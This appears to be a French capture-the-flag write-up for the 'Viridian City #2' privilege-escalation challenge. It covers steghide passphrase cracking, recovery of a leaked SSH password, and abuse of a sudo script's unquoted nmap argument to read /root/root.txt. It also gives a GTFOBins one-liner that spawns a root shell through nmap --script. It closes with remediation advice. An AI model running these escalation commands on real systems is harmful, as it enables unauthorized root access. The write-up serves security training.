# Viridian City #2

- **Catégorie :** privesc
- **Difficulté :** medium (1494 pts)
- **Cible :** `10.10.0.11` (viridian_city)
- **Objectif :** récupérer le `root.txt` (escalade de privilèges)
- **Pré-requis :** accès `ash` obtenu lors de Viridian City #1
- **Flag :** `EPI{********}`

> Suite du #1 : le mot de passe d'`ash` était planqué en **stégano** dans `viridian.jpg`.
> La note révèle que le *Gym Leader de Viridian* (Giovanni) dirige la Team Rocket - et
> `ash` finit par « devenir le meilleur » en passant root.

---

## Résumé de la chaîne d'exploitation

```
Accès initial : www-data (RCE WordPress, cf. Viridian City #1)
  └─> .bash_history d'ash (lisible par www-data)  →  steghide embed viridian.jpg
        └─> stegseek + wordlist "pokémon+2 chiffres"  →  passphrase dragonite42
              └─> message.txt  →  mot de passe SSH d'ash
                    └─> ssh ash  →  sudo -l  →  (ALL) /opt/discover_new_pokemon.sh
                          └─> le script fait `nmap $TARGET` (variable NON quotée)
                                └─> injection d'options nmap via sudo (GTFOBins)
                                      └─> nmap -iL /root/root.txt  →  flag leaké dans l'erreur  🏁
```

---

## Techniques utilisées

- Lecture d'un `.bash_history` mal protégé (world-readable) → découverte du vecteur stégano
- Cassage de passphrase **steghide** avec wordlist ciblée (`stegseek`)
- Extraction d'un secret caché dans une image JPEG (mot de passe en clair)
- Pivot utilisateur (`www-data → ash`) par réutilisation du secret exfiltré
- Énumération des privilèges sudo (`sudo -l`)
- **Abus d'un script sudo appelant `nmap` avec une variable non quotée** → injection d'arguments
- **Évasion nmap via sudo** (GTFOBins) : lecture de fichier arbitraire (`-iL`) en root

## Outils utilisés

`steghide`, `stegseek`, `ssh`, `sudo`, `nmap`

---

## 1. Découverte du vecteur - `.bash_history` d'ash

Depuis le shell `www-data` (RCE WordPress du #1), le `.bash_history` d'`ash` est
**lisible par tous** (`-rw-r--r-- ash ash`) :

```bash
cat /home/ash/.bash_history
```

```
alias ll='ls -alh --color=auto'
ll
cat ~/.ssh/id_rsa.pub
steghide embed -cf ./viridian.jpg -ef ./message.txt
rm message.txt
rm pokemon_wordlist
exit
```

**Révélation :** `ash` a **embarqué un `message.txt` dans `viridian.jpg`** avec `steghide`,
puis supprimé le fichier source. Le `viridian.jpg` du home contient donc un secret caché
(l'image affichée sur le site est identique visuellement mais **sans** les données steghide).

---

## 2. Cassage de la passphrase steghide

L'image est exfiltrée vers Kali (`/dev/tcp` faute de `nc` sur la cible). La passphrase
n'est pas dans `rockyou` (échec `stegseek`), mais la mention d'une **`pokemon_wordlist`**
dans l'historique + la convention du chall (pokémon + 2 chiffres) orientent la wordlist :

```bash
stegseek viridian.jpg /tmp/viridian/pw_gen1.txt
```

```
[i] Found passphrase: "dragonite42"
[i] Original filename: "message.txt".
[i] Extracting to "viridian.jpg.out".
```

Contenu de `message.txt` :

```
Private Note - Do Not Leave Behind
...
- PC Login: ash
- Password: 1_al50_wAnNA_b3_tH3_H3r0_0f_v1r1D1an
...
```

**Mot de passe SSH d'`ash` récupéré.**

---

## 3. Pivot vers `ash` & énumération sudo

```bash
ssh ash@10.10.0.11        # 1_al50_wAnNA_b3_tH3_H3r0_0f_v1r1D1an
sudo -l
```

```
User ash may run the following commands on viridian_city:
    (ALL) /opt/discover_new_pokemon.sh
```

`ash` peut exécuter ce script **en tant que n'importe quel utilisateur (donc root)**.
Contenu du script :

```bash
#!/bin/bash
if [ $# -lt 1 ]; then echo "Usage: $0 <route|location>"; exit 1; fi
TARGET="$1"
...
nmap $TARGET          # ← variable NON quotée
...
```

**Vulnérabilité :** `$TARGET` est passé à `nmap` **sans guillemets**. On peut donc
**injecter des options nmap**, et `nmap` lancé en root = évasion connue (**GTFOBins**).

---

## 4. Exploitation - file read nmap en root (GTFOBins)

`nmap -iL <fichier>` parse le fichier comme une **liste d'hôtes** ; chaque ligne non
résolvable est **recrachée dans un message d'erreur** → lecture de fichier arbitraire.
Comme le script re-découpe `$TARGET`, on passe l'option **et** son argument dans une
seule chaîne quotée :

```bash
sudo /opt/discover_new_pokemon.sh "-iL /root/root.txt"
```

```
Scanning habitat: -iL /root/root.txt
...
Failed to resolve "EPI{********}".
WARNING: No targets were specified, so 0 hosts scanned.
```

> **Détail crucial - les guillemets :** sans eux, le shell crée deux arguments (`$1=-iL`,
> `$2=/root/root.txt`) alors que le script n'utilise que `$1` → `nmap -iL` sans argument
> (« option '-iL' requires an argument »). Avec les guillemets, `$1 = "-iL /root/root.txt"`
> puis le `$TARGET` **non quoté** dans `nmap $TARGET` est re-splitté en `-iL` +
> `/root/root.txt`. C'est précisément la faille : le script ne quote jamais son entrée.

**Le flag apparaît dans le message d'erreur** `Failed to resolve`.

> Variante shell root complet (si besoin de fouiller `/root`) :
> ```bash
> TF=$(mktemp); echo 'os.execute("/bin/bash")' > "$TF"
> sudo /opt/discover_new_pokemon.sh "--script=$TF"
> ```

```
EPI{********}
```

🏁 **Challenge validé (root).**

---

## Remédiations (bonnes pratiques défensives)

- **Toujours quoter les variables dans les scripts shell** (`nmap "$TARGET"`) : l'absence
  de guillemets permet l'injection d'arguments (word splitting) - ici, une option nmap
  suffit à transformer un scan en lecture de fichier root / exécution de code.
- **Ne jamais accorder `sudo` sur un binaire/script qui appelle un outil « riche »**
  (`nmap`, `find`, `vi`, `awk`, `tar`…) : ces outils offrent des primitives d'exécution
  ou de lecture arbitraire → escalade triviale (cf. GTFOBins). Restreindre au strict
  nécessaire, valider les arguments par liste blanche.
- **Durcir la config sudo** : préférer des commandes complètes et figées (chemin +
  arguments imposés) plutôt qu'un script acceptant une entrée utilisateur libre.
- **Ne pas laisser de secrets dans un `.bash_history`** ni le rendre world-readable :
  ici il a divulgué toute la chaîne (fichier stégano, manipulation de clés SSH).
- **La stéganographie n'est pas du chiffrement** : un mot de passe planqué dans une image
  reste extractible (passphrase faible cassée en secondes). Ne jamais y stocker de secret.
- **Politique de mots de passe robuste** : la passphrase steghide (`dragonite42`) suivait
  le même schéma prévisible « pokémon + 2 chiffres » que le compte WordPress, cassé par
  une wordlist ciblée.
